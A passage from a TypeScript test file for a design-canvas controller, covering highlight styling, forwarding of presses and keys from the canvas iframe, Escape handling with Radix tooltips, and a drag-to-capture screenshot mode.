  const { readFileSync } = await import("node:fs");
  const css = readFileSync(new URL("./styles.css", import.meta.url), "utf8");
  expect(css).toMatch(/\.mark\.jump-highlight \{[^}]*border: 4px solid transparent;[^}]*border-radius: 1px;[^}]*box-shadow: 0 0 16px 2px color-mix\(in srgb, var\(--affordance-accent\) 45%, transparent\);[^}]*animation: frame-jump-fade 1\.2s linear forwards, doan-work-glow 2\.4s var\(--ease-state\) infinite;/);
  expect(css).toMatch(/\.mark\.jump-highlight::before \{[^}]*content: "";[^}]*position: absolute;[^}]*inset: -4px;[^}]*padding: 4px;[^}]*border-radius: inherit;[^}]*background: linear-gradient\(135deg, var\(--affordance-accent\) 0%, var\(--indigo-600\) 25%, var\(--affordance-accent\) 50%, var\(--indigo-600\) 75%, var\(--affordance-accent\) 100%\);[^}]*background-size: 200% 200%;[^}]*mask: linear-gradient\(#000 0 0\) content-box, linear-gradient\(#000 0 0\);[^}]*mask-composite: exclude;[^}]*animation: doan-work-travel 4\.8s linear infinite;/);
  expect(css).toContain(".mark.jump-highlight:not(.jump-point) { margin: -4px; }");
  expect(css).toMatch(/@keyframes frame-jump-fade \{ 0%, 66\.6667% \{ opacity: 1; \} 100% \{ opacity: 0; \} \}/);
  expect(css).toContain("@media (prefers-reduced-motion: reduce) { .mark.jump-highlight, .mark.jump-highlight::before { animation: none; } }");
  expect(css).toContain("@media (prefers-reduced-transparency: reduce) { .mark.jump-highlight { box-shadow: none; } .mark.jump-highlight:not(.working) { animation-name: frame-jump-fade; } }");
  expect(css).toContain("@media (forced-colors: active) { .mark.jump-highlight { border-width: 3px; border-color: Highlight; box-shadow: none; } .mark.jump-highlight:not(.jump-point) { margin: -3px; } .mark.jump-highlight::before { display: none; } }");
  expect(css).toMatch(/\.mark\.jump-highlight\.jump-point \{ border-radius: 50%; \}/);
  expect(css).not.toMatch(/\.mark\.jump-highlight[^{]*\{[^}]*0 0 0 1px var\(--surface-panel\)/);
  expect(css).not.toMatch(/\.mark\.jump-highlight \{[^}]*--affordance-backdrop-pressed/);
});

// The composer's preset lists close on any outside press, but the app document never sees one inside
// the out-of-process canvas: the canvas posts each pointerdown.
describe("canvas press", () => {
  afterEach(() => vi.unstubAllGlobals());
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };

  it("notifies every subscriber of each press, through a subscription that works detached, until it unsubscribes", () => {
    const h = harness();
    try {
      const { canvasPress } = h.controller;
      const first = vi.fn(), second = vi.fn();
      const stopFirst = canvasPress(first);
      canvasPress(second);
      h.receive({ type: "press" });
      expect([first.mock.calls.length, second.mock.calls.length]).toEqual([1, 1]);
      stopFirst();
      h.receive({ type: "press" });
      expect([first.mock.calls.length, second.mock.calls.length]).toEqual([1, 2]);
      // From any other window it is not the canvas's press.
      h.host.dispatchEvent(Object.assign(new Event("message"), { data: { type: "press" }, origin: "null", source: {} }));
      expect(second).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });

  // Find's area touched last: a press or a wheel in the canvas iframe is the board's; hover activity is not.
  it("canvasTouch hears the canvas's presses and wheels, only from its own window, and not its hover activity", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      const stop = h.controller.canvasTouch(listener);
      h.receive({ type: "press" });
      h.receive({ type: "wheel", dx: 0, dy: 10, ctrl: false, meta: false, deltaMode: 0, x: 5, y: 5 });
      h.receive({ type: "activity" });
      expect(listener).toHaveBeenCalledTimes(2);
      h.host.dispatchEvent(Object.assign(new Event("message"), { data: { type: "wheel", dx: 0, dy: 10, ctrl: false, meta: false, deltaMode: 0, x: 5, y: 5 }, origin: "null", source: {} }));
      expect(listener).toHaveBeenCalledTimes(2);
      stop();
      h.receive({ type: "press" });
      expect(listener).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });

  it("selection messages and command replies are not presses", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      h.controller.canvasPress(listener);
      h.select(1);
      h.receive({ type: "clear", seq: 2 });
      h.controller.selectFrame(3, "hero");
      h.select(3, { target: { ...h.target, element: null, path: [], tag: "section" } });
      h.controller.command("reload");
      h.layout();
      h.select(1, { answer: "select-anchor" });
      expect(listener).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  // A list closed by the press takes its focused search box with it; focus must go to the canvas area, never body.
  it("a press that removes the focused element moves focus to the canvas area; otherwise focus stays", () => {
    const h = harness();
    try {
      const body = { tagName: "BODY" };
      Object.assign(h.doc, { body });
      const search = { tagName: "INPUT", isConnected: true };
      h.doc.activeElement = search;
      const stop = h.controller.canvasPress(() => { search.isConnected = false; h.doc.activeElement = body; });
      h.receive({ type: "press" });
      expect(h.viewport.focus).toHaveBeenCalledExactlyOnceWith({ preventScroll: true, focusVisible: false });
      stop();
      h.viewport.focus.mockClear();
      // Nothing closed: the field keeps focus (a right press moves nothing by itself).
      const field = { tagName: "DIV", isConnected: true };
      h.doc.activeElement = field;
      h.controller.canvasPress(() => {});
      h.receive({ type: "press" });
      // An ⌥-press already put focus in the canvas frame.
      const input = { tagName: "INPUT", isConnected: true };
      h.doc.activeElement = input;
      h.controller.canvasPress(() => { input.isConnected = false; h.doc.activeElement = h.current(); });
      h.receive({ type: "press" });
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });
});

describe("capture", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  type Area = { x: number; y: number; width: number; height: number };
  const harness = () => {
    const h = selectionHarness();
    h.layout({ document: "doc" });
    const queued: FrameRequestCallback[] = [];
    vi.stubGlobal("requestAnimationFrame", (callback: FrameRequestCallback) => queued.push(callback));
    vi.stubGlobal("cancelAnimationFrame", vi.fn());
    const nextFrame = () => { for (const callback of queued.splice(0)) callback(0); };
    return Object.assign(h, { queued, nextFrame });
  };
  const captureLayer = (h: H) => h.layer.after.mock.calls[0]?.[0] as FakeMark & EventTarget & { setAttribute: ReturnType<typeof vi.fn> };
  const marquee = (h: H) => captureLayer(h).children[0]!;
  const captureShown = (h: H) => captureLayer(h) !== undefined && !captureLayer(h).hidden;
  const dragShown = (h: H) => !h.layer.hidden;
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const pointer = (h: H, type: string, over: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true }), { button: 0, pointerId: 1, clientX: 0, clientY: 0, ...over });
    captureLayer(h).dispatchEvent(event);
    return event;
  };
  const drag = (h: H, from: { x: number; y: number }, to: { x: number; y: number }) => {
    pointer(h, "pointerdown", { clientX: from.x, clientY: from.y });
    pointer(h, "pointermove", { clientX: to.x, clientY: to.y });
    pointer(h, "pointerup", { clientX: to.x, clientY: to.y });
  };
  const keyEvent = (type: "keydown" | "keyup", code: string, over: Record<string, unknown> = {}) => {
    const { target, ...rest } = over;
    const key = code === "Space" ? " " : code === "Escape" ? "Escape" : code.slice(3).toLowerCase();
    const event = Object.assign(new Event(type, { cancelable: true }), { code, key, ...rest });
    if (target !== undefined) Object.defineProperty(event, "target", { get: () => target });
    return event;
  };
  const press = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keydown", code, over); h.host.dispatchEvent(event); return event; };
  const release = (h: H, code: string) => { const event = keyEvent("keyup", code); h.host.dispatchEvent(event); return event; };
  const canvasKey = (h: H, key: string, over: Record<string, unknown> = {}) => h.receive({ type: "key", key, seq: 0, ...over });
  // App's half: each area it is told about, and the snapshot call it hands back, settled by the test.
  const listen = (h: H) => {
    const areas: Area[] = [];
    const shots: { resolve: () => void; reject: (error: unknown) => void }[] = [];
    const seen: { capturing: boolean; layer: boolean }[] = [];
    const take = vi.fn(() => new Promise<void>((resolve, reject) => { shots.push({ resolve, reject }); }));
    h.controller.onCapture(area => { areas.push(area); seen.push({ capturing: h.state().capturing, layer: captureShown(h) }); return take; });
    return { areas, shots, take, seen };
  };
  const flush = async () => { for (let i = 0; i < 4; i++) await Promise.resolve(); };
  const snapshot = (h: H) => h.doc.documentElement.hasAttribute("data-capture-snapshot");

  it("starts capture mode with its own layer right after the drag layer, and clears the hover but not the selection", () => {
    const h = harness();
    try {
      expect(initialCanvasState().capturing).toBe(false);
      h.select(1);
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(false);
      expect(h.controller.startCapture()).toBe(true);
      expect(h.state()).toMatchObject({ capturing: true, picking: false, tool: "select" });
      const layer = captureLayer(h);
      expect(h.layer.after).toHaveBeenCalledExactlyOnceWith(layer);
      expect(layer.className).toBe("capture-layer");
      expect(layer.setAttribute).toHaveBeenCalledWith("aria-hidden", "true");
      expect(marquee(h).className).toBe("capture-marquee");
      expect(marquee(h).hidden).toBe(true);
      expect(captureShown(h)).toBe(true);
      expect(dragShown(h)).toBe(false);
      // POSTMORTEM 2026-10-23: the iframe gets no pointermove under the layer and its pointerout cannot be trusted.
      expect(posted(h).at(-1)).toMatchObject({ type: "hover-leave" });
      expect(h.markOf("hover")?.hidden).toBe(true);
      h.receive({ type: "hover", seq: 5, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(true);
      expect(h.markOf("selected")?.hidden).toBe(false);
      expect(h.state().selection).toMatchObject({ element: h.target.element });
      expect(posted(h).some(message => message.type === "clear")).toBe(false);
      expect(h.controller.startCapture()).toBe(true);
      expect(h.layer.after).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("does not start without a drawn board: loading, unlisted, no canvas", () => {
    const h = harness();
    try {
      h.controller.openCanvas("/repo", h.other);
      expect(h.state().status).toBe("loading");
      expect(h.controller.startCapture()).toBe(false);
      expect(h.state().capturing).toBe(false);
      h.layout({ href: "http://localhost/t/k/f/.doan/canvases/unlisted.html", document: "doc2" });
      expect(h.state().unlisted).toBe(true);
      expect(h.controller.startCapture()).toBe(false);
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [] }]);
      expect(h.state().open).toBeNull();
      expect(h.controller.startCapture()).toBe(false);
      expect(h.state().capturing).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("the button again ends capture mode with nothing taken, and the tool stays", () => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      h.controller.cancelCapture();
      expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
      expect(captureShown(h)).toBe(false);
      expect(areas).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("Esc ends capture mode wherever focus is, before Hand and the selection", () => {
    const h = harness();
    try {
      h.select(1);
      h.controller.startCapture();
      expect(press(h, "Escape").defaultPrevented).toBe(true);
      expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
      expect(h.state().selection).not.toBeNull();
      h.controller.startCapture();
      press(h, "Escape", { target: { tagName: "TEXTAREA", isContentEditable: false } });
      expect(h.state().capturing).toBe(false);
      // From a focused canvas, the injected script forwards it.
      h.controller.startCapture();
      canvasKey(h, "Escape");
      expect(h.state().capturing).toBe(false);
      expect(h.state().selection).not.toBeNull();
      press(h, "KeyH");
      h.controller.startCapture();
      press(h, "Escape");
      expect(h.state()).toMatchObject({ capturing: false, tool: "hand" });
      expect(dragShown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  // One Escape with a toolbar tooltip open: Radix calls onEscapeKeyDown at document capture and prevents it, then the
  // focused target, then window keydown. The canvas takes the same single step as with no tooltip.
  const BUTTON = { tagName: "BUTTON", isContentEditable: false }, FIELD = { tagName: "TEXTAREA", isContentEditable: false };
  const walk = (node: unknown): { type: unknown; props: Record<string, unknown> }[] => {
    if (Array.isArray(node)) return node.flatMap(walk);
    if (!node || typeof node !== "object" || !("props" in node)) return [];
    const element = node as { type: unknown; props: Record<string, unknown> };
    return [element, ...walk(element.props.children)];
  };
  const escapeOnce = (h: H, { tooltip, target = BUTTON, targetCloses = false, over = {} }: { tooltip: boolean; target?: object; targetCloses?: boolean; over?: Record<string, unknown> }) => {
    const event = keyEvent("keydown", "Escape", { target, ...over });
    if (tooltip) {
      const toolbar = CanvasTools({ tool: "select", picking: false, capturing: h.state().capturing, onTool: () => {}, picker: { enabled: true, reason: null, onToggle: () => {} },
        capture: { enabled: true, reason: null, onToggle: () => {} }, player: { kind: "play", tooltip: "Play prototype", onPlay: () => {}, open: false, onOpenChange: () => {}, drawer: null }, exporter: { reason: null, onExport: () => {} }, onEscape: (escape: KeyboardEvent) => h.controller.toolbarEscape(escape) });
      const content = walk(toolbar).find(element => element.type === TooltipContent)!;
      (content.props.onEscapeKeyDown as ((event: Event) => void) | undefined)?.(event);
      if (!event.defaultPrevented) event.preventDefault();
    }
    if (targetCloses) event.preventDefault();
    h.host.dispatchEvent(event);
  };
  const steps = (h: H) => posted(h).filter(m => m.type === "select-parent").length;

  // toolbarEscape takes the first preventDefault after onEscapeKeyDown as Radix's own. Pinned against the installed
  // Radix: the layer calls onEscapeKeyDown, then prevents and dismisses only if still unprevented.
  it("the installed Radix tooltip calls onEscapeKeyDown, then prevents the Escape and closes", () => {
    const read = (name: string) => readFileSync(createRequire(import.meta.url).resolve(name), "utf8");
    expect(read("@radix-ui/react-tooltip")).toMatch(/DismissableLayer,\s*\{\s*asChild: true,\s*disableOutsidePointerEvents: false,\s*onEscapeKeyDown,\s*onPointerDownOutside,\s*onFocusOutside: \(event\) => event\.preventDefault\(\),\s*onDismiss: onClose,/);
    expect(read("@radix-ui/react-dismissable-layer")).toMatch(/onEscapeKeyDown\?\.\(event\);\s*if \(!event\.defaultPrevented && onDismiss\) \{\s*event\.preventDefault\(\);\s*onDismiss\(\);\s*\}/);
  });

  it("with a toolbar tooltip open, one Escape ends capture mode as with no tooltip, and goes no further", () => {
    for (const tooltip of [false, true]) {
      const h = harness();
      try {
        h.select(1);
        h.controller.startCapture();
        escapeOnce(h, { tooltip });
        // Capture ends; the selection is the next Escape's step, not this one's.
        expect(h.state(), `tooltip ${tooltip}`).toMatchObject({ capturing: false, tool: "select" });
        expect(h.state().selection, `tooltip ${tooltip}`).not.toBeNull();
        // A step is a select-parent the canvas answers later, so only the commands sent show which steps were taken.
        expect(steps(h), `tooltip ${tooltip}`).toBe(0);
        escapeOnce(h, { tooltip });
        expect(steps(h), `tooltip ${tooltip}`).toBe(1);
        stepAnswer(h);
        expect(h.state().selection, `tooltip ${tooltip}`).toBeNull();
        press(h, "KeyH");
        h.controller.startCapture();
        escapeOnce(h, { tooltip });
        expect(h.state(), `tooltip ${tooltip}`).toMatchObject({ capturing: false, tool: "hand" });
      } finally { h.controller.dispose(); }
    }
  });

  // Add to message follows the toolbar's tooltip Escape rule.
  it("with Add to message's tooltip open, one Escape on it steps the selection out once, as with no tooltip", async () => {
    const { BubbleAddButton } = await import("./BubbleAdd");
    for (const tooltip of [false, true]) {
      const h = harness();
      try {
        h.select(1);
        const event = keyEvent("keydown", "Escape", { target: BUTTON });
        if (tooltip) {
          const bubble = BubbleAddButton({ enabled: true, reason: null, button: { current: null }, onEscape: (escape: KeyboardEvent) => h.controller.toolbarEscape(escape) });
          const content = walk(bubble).find(element => element.type === TooltipContent)!;
          (content.props.onEscapeKeyDown as (event: Event) => void)(event);
          if (!event.defaultPrevented) event.preventDefault();
        }
        h.host.dispatchEvent(event);
        expect(steps(h), `tooltip ${tooltip}`).toBe(1);
      } finally { h.controller.dispose(); }
    }
  });

  it("with a toolbar tooltip open, an Escape from the composer takes the composer's rules: its `/` list keeps capture mode, a plain field ends it, a composition does nothing", () => {
    for (const tooltip of [false, true]) {
      const h = harness();
      try {
        h.select(1);
        h.controller.startCapture();
        // The `/` list closes on it, so capture mode stays, with or without the tooltip.
        escapeOnce(h, { tooltip, target: FIELD, targetCloses: true });
        expect(h.state().capturing, `tooltip ${tooltip}`).toBe(true);
        escapeOnce(h, { tooltip, target: FIELD, over: { isComposing: true } });
        escapeOnce(h, { tooltip, target: FIELD, over: { keyCode: 229 } });
        expect(h.state().capturing, `tooltip ${tooltip}`).toBe(true);
        escapeOnce(h, { tooltip, target: FIELD });
        expect(h.state().capturing, `tooltip ${tooltip}`).toBe(false);
        // Without capture, a field keeps its own Escape, and so does the `/` list or a menu that closed on it: the
        // selection takes no step and Hand stays.
        escapeOnce(h, { tooltip, target: FIELD });
        escapeOnce(h, { tooltip, target: FIELD, targetCloses: true });
        escapeOnce(h, { tooltip, target: BUTTON, targetCloses: true });
        expect(h.state().selection, `tooltip ${tooltip}`).not.toBeNull();
        expect(steps(h), `tooltip ${tooltip}`).toBe(0);
        press(h, "KeyH");
        escapeOnce(h, { tooltip, target: FIELD });
        expect(h.state().tool, `tooltip ${tooltip}`).toBe("hand");
        expect(steps(h), `tooltip ${tooltip}`).toBe(0);
      } finally { h.controller.dispose(); }
    }
  });

  // The app document never sees an Escape pressed in the canvas, so the controller re-dispatches it there:
  // an open layer takes it at capture, else window keydown takes the canvas's step (the toolbar tooltip aside).
  describe("an Escape forwarded from the canvas", () => {
    // `layer`: what an open Radix layer does at the document's capture phase; the event then bubbles to the window.
    const forwarding = (h: H, layer: { value: "none" | "tooltip" | "popover" }) => {
      const sent: Event[] = [];
      Object.assign(h.doc, {
        querySelector: (selector: string) => layer.value === "tooltip" && selector.includes(".doan-canvas-tools") ? {} : null,
        dispatchEvent: (event: Event) => {
          sent.push(event);
          if (layer.value === "tooltip") h.controller.toolbarEscape(event as KeyboardEvent);
          // Radix's DismissableLayer dismisses the top layer and prevents the Escape.
          if (layer.value !== "none") { event.preventDefault(); layer.value = "none"; }
          if (event.bubbles) h.host.dispatchEvent(event);
          return !event.defaultPrevented;
        },
      });
      return sent;
    };

    it("closes an open toolbar tooltip and takes the canvas's step once", () => {
      const h = harness();
      try {
        const layer = { value: "tooltip" as "none" | "tooltip" | "popover" };
        const sent = forwarding(h, layer);
        h.controller.startCapture();
        canvasKey(h, "Escape");
        expect(sent).toHaveLength(1);
        expect(sent[0]).toMatchObject({ type: "keydown", key: "Escape", bubbles: true, cancelable: true });
        expect(layer.value).toBe("none");
        // Capture ends; the selection is the next Escape's step, not this one's.
        expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
        h.select(10);
        layer.value = "tooltip";
        canvasKey(h, "Escape");
        stepAnswer(h);
        expect(h.state().selection).toBeNull();
        expect(steps(h)).toBe(1);
        // The next Escape on the app's document is not taken for the tooltip's.
        h.select(30);
        press(h, "Escape");
        stepAnswer(h);
        expect(h.state().selection).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("closes another open Radix layer and goes no further, as the same Escape in the app does", () => {
      const h = harness();
      try {
        const layer = { value: "popover" as "none" | "tooltip" | "popover" };
        forwarding(h, layer);
        h.controller.startCapture();
        canvasKey(h, "Escape");
        expect(layer.value).toBe("none");
        expect(h.state().capturing).toBe(true);
        canvasKey(h, "Escape");
        expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
        h.select(10);
        canvasKey(h, "Escape");
        stepAnswer(h);
        expect(h.state().selection).toBeNull();
        expect(steps(h)).toBe(1);
      } finally { h.controller.dispose(); }
    });
  });

  it("the toolbar's Select or Hand ends capture mode and switches to that tool", () => {
    const h = harness();
    try {
      h.controller.startCapture();
      h.controller.setTool("hand");
      expect(h.state()).toMatchObject({ capturing: false, tool: "hand" });
      expect(captureShown(h)).toBe(false);
      expect(dragShown(h)).toBe(true);
      h.controller.startCapture();
      h.controller.setTool("hand");
      expect(h.state()).toMatchObject({ capturing: false, tool: "hand" });
      h.controller.startCapture();
      h.controller.setTool("select");
      expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
      expect(dragShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("ignores V, H and Space in capture mode, from the app and from the canvas", () => {
    const h = harness();
    try {
      h.controller.startCapture();
      expect(press(h, "KeyH").defaultPrevented).toBe(false);
      canvasKey(h, "H");
      expect(h.state()).toMatchObject({ capturing: true, tool: "select" });
      expect(press(h, "Space").defaultPrevented).toBe(false);
      h.doc.activeElement = h.current();
      canvasKey(h, "Space", { down: true });
      expect(dragShown(h)).toBe(false);
      release(h, "Space");
      h.doc.activeElement = null;
      h.controller.cancelCapture();
      press(h, "KeyH");
      h.controller.startCapture();
      expect(press(h, "KeyV").defaultPrevented).toBe(false);
      canvasKey(h, "V");
      expect(h.state()).toMatchObject({ capturing: true, tool: "hand" });
      expect(dragShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("Hand's drag layer goes down for capture mode and comes back when it ends, a landed capture too", () => {
    const h = harness();
    try {
      listen(h);
      press(h, "KeyH");
      expect(dragShown(h)).toBe(true);
      h.controller.startCapture();
      expect(dragShown(h)).toBe(false);
      expect(captureShown(h)).toBe(true);
      h.controller.cancelCapture();
      expect(dragShown(h)).toBe(true);
      h.controller.startCapture();
      drag(h, { x: 10, y: 10 }, { x: 200, y: 200 });
      expect(h.state()).toMatchObject({ capturing: false, tool: "hand" });
      expect(dragShown(h)).toBe(true);
      expect(captureShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a pick and capture mode never run together: starting one cancels the other", () => {
    const h = harness();
    try {
      const picked = vi.fn();
      h.controller.onPicked(picked);
      h.controller.pick();
      expect(h.controller.startCapture()).toBe(true);
      expect(h.state()).toMatchObject({ capturing: true, picking: false });
      expect(picked).toHaveBeenCalledExactlyOnceWith({ kind: "cancelled" });
      expect(posted(h).at(-2)).toMatchObject({ type: "pick-cancel" });
      expect(h.controller.pick()).toBe(true);
      expect(h.state()).toMatchObject({ capturing: false, picking: true });
      expect(captureShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it.each([
    ["a canvas switch", (h: H) => h.controller.openCanvas("/repo", h.other)],
    ["a close", (h: H) => h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [h.other] }])],
    ["the Overview", (h: H) => h.controller.showOverview()],
    ["an unlisted page", (h: H) => h.layout({ href: "http://localhost/t/k/f/.doan/canvases/unlisted.html", document: "doc2" })],
    ["a link to another canvas", (h: H) => h.layout({ href: h.other.url, document: "doc2" })],
    ["another canvas ID at the path", (h: H) => h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [{ ...h.row, id: "a2", rev: 1 }, h.other] }])],
  ])("ends with the board it was on: %s", (_, end) => {
    const h = harness();
    try {
      h.controller.startCapture();
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      end(h);
      expect(h.state().capturing).toBe(false);
      expect(captureShown(h)).toBe(false);
      expect(captureLayer(h).captured?.size).toBe(0);
    } finally { h.controller.dispose(); }
  });

  it("ends when a reload fails to lay out", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      h.controller.startCapture();
      h.controller.command("reload");
      expect(h.state().capturing).toBe(true);
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state()).toMatchObject({ status: "failed", capturing: false });
      expect(captureShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it.each([
    ["Home or Settings", (h: H) => h.controller.setWorkspaceActive(false)],
    ["the Overview or a modal", (h: H) => h.controller.setCanvasPage(false)],
  ])("ends when the canvas page goes for %s", (_, leave) => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      leave(h);
      expect(h.state().capturing).toBe(false);
      expect(captureShown(h)).toBe(false);
      expect(areas).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  // Leaving mid-drag must release the drag too, or a dropped drag would hold the layer up off the page.
  it.each([
    ["Home or Settings", (h: H) => h.controller.setWorkspaceActive(false)],
    ["the Overview or a modal", (h: H) => h.controller.setCanvasPage(false)],
  ])("a drag in progress ends with capture mode when the canvas page goes for %s; its late release takes nothing", (_, leave) => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      pointer(h, "pointermove", { clientX: 200, clientY: 200 });
      expect(marquee(h).hidden).toBe(false);
      leave(h);
      expect(h.state().capturing).toBe(false);
      expect(captureShown(h)).toBe(false);
      expect(marquee(h).hidden).toBe(true);
      expect(captureLayer(h).captured?.size).toBe(0);
      pointer(h, "pointerup", { clientX: 200, clientY: 200 });
      expect(areas).toEqual([]);
      expect(h.queued).toHaveLength(0);
      expect(snapshot(h)).toBe(false);
      expect(captureShown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a reload keeps capture mode and the drag in progress; a release before the new document lays out takes nothing", () => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      h.controller.command("reload");
      expect(h.state()).toMatchObject({ capturing: true });
      expect(captureShown(h)).toBe(true);
      expect(captureLayer(h).captured?.has(1)).toBe(true);
      pointer(h, "pointermove", { clientX: 300, clientY: 250 });
      expect(marquee(h).hidden).toBe(false);
      pointer(h, "pointerup", { clientX: 300, clientY: 250 });
      expect(areas).toEqual([]);
      expect(h.state().capturing).toBe(true);
      expect(captureShown(h)).toBe(true);
      expect(marquee(h).hidden).toBe(true);
      expect(captureLayer(h).captured?.size).toBe(0);
      h.layout({ document: "doc2" });
      drag(h, { x: 100, y: 100 }, { x: 300, y: 250 });
      expect(areas).toEqual([{ x: 100, y: 100, width: 200, height: 150 }]);
    } finally { h.controller.dispose(); }
  });

  it("a same-ID move keeps capture mode", () => {
    const h = harness();
    try {
      h.controller.startCapture();
      const moved = { ...h.row, path: ".doan/canvases/flows/a.html", url: "http://localhost/t/k/f/.doan/canvases/flows/a.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [moved, h.other] }]);
      expect(h.state()).toMatchObject({ capturing: true, shown: moved.path });
      expect(captureShown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a drag draws the marquee in the area's px, clipped; a release ends capture mode, then hands App the area in window px", () => {
    const h = harness();
    try {
      h.viewport.getBoundingClientRect = () => ({ left: 240, top: 48, right: 1040, bottom: 648, x: 240, y: 48, width: 800, height: 600 }) as DOMRect;
      const { areas, seen } = listen(h);
      h.controller.startCapture();
      const down = pointer(h, "pointerdown", { clientX: 340, clientY: 98 });
      expect(down.defaultPrevented).toBe(true);
      expect(captureLayer(h).captured?.has(1)).toBe(true);
      expect(h.viewport.focus).not.toHaveBeenCalled();
      pointer(h, "pointermove", { clientX: 640, clientY: 298 });
      expect(marquee(h).hidden).toBe(false);
      expect(marquee(h).style).toMatchObject({ left: "100px", top: "50px", width: "300px", height: "200px" });
      pointer(h, "pointermove", { clientX: 2000, clientY: -100 });
      expect(marquee(h).style).toMatchObject({ left: "100px", top: "0px", width: "700px", height: "50px" });
      pointer(h, "pointermove", { clientX: 640, clientY: 298 });
      // A wheel pan during the drag moves the canvas under a fixed marquee.
      h.controller.wheel({ dx: 30, dy: 40, ctrl: false, meta: false, deltaMode: 0 }, { x: 0, y: 0 });
      expect(marquee(h).style).toMatchObject({ left: "100px", top: "50px", width: "300px", height: "200px" });
      // The layer is still up when the release comes, so the release never reaches the iframe.
      expect(captureShown(h)).toBe(true);
      pointer(h, "pointerup", { clientX: 640, clientY: 298 });
      expect(areas).toEqual([{ x: 340, y: 98, width: 300, height: 200 }]);
      // App hears of the area after capture mode has ended and the layer is down.
      expect(seen).toEqual([{ capturing: false, layer: false }]);
      expect(h.state()).toMatchObject({ capturing: false, tool: "select" });
      expect(captureLayer(h).captured?.size).toBe(0);
      expect(marquee(h).hidden).toBe(true);
      expect(posted(h).some(message => message.type === "select-anchor" || message.type === "clear")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("Esc during a drag ends capture mode, but the layer stays up until that pointer's release, which takes nothing", () => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      pointer(h, "pointermove", { clientX: 200, clientY: 200 });
      press(h, "Escape");
      expect(h.state().capturing).toBe(false);
      expect(marquee(h).hidden).toBe(true);
      expect(captureShown(h)).toBe(true);
      pointer(h, "pointermove", { clientX: 300, clientY: 300 });
      expect(marquee(h).hidden).toBe(true);
      pointer(h, "pointerup", { clientX: 300, clientY: 300 });
      expect(captureShown(h)).toBe(false);
      expect(areas).toEqual([]);
      expect(h.state().capturing).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a click or a drag under 8 px takes nothing and capture mode goes on", () => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      drag(h, { x: 50, y: 50 }, { x: 50, y: 50 });
      drag(h, { x: 50, y: 50 }, { x: 57, y: 300 });
      expect(areas).toEqual([]);
      expect(h.state().capturing).toBe(true);
      expect(captureShown(h)).toBe(true);
      drag(h, { x: 50, y: 50 }, { x: 58, y: 58 });
      expect(areas).toEqual([{ x: 50, y: 50, width: 8, height: 8 }]);
    } finally { h.controller.dispose(); }
  });

  it("only the primary button drags", () => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
      pointer(h, "pointerdown", { button: 2, clientX: 10, clientY: 10 });
      pointer(h, "pointermove", { clientX: 200, clientY: 200 });
      expect(marquee(h).hidden).toBe(true);
      pointer(h, "pointerup", { clientX: 200, clientY: 200 });
      expect(areas).toEqual([]);
      expect(h.state().capturing).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it.each([
    ["pointercancel", (h: H) => { pointer(h, "pointercancel"); }],
    ["lostpointercapture", (h: H) => { pointer(h, "lostpointercapture"); }],
    ["the app losing focus", (h: H) => { h.doc.hasFocus = () => false; h.host.dispatchEvent(new Event("blur")); }],
  ])("%s drops only the drag; capture mode goes on", (_, interrupt) => {
    const h = harness();
    try {
      const { areas } = listen(h);
      h.controller.startCapture();
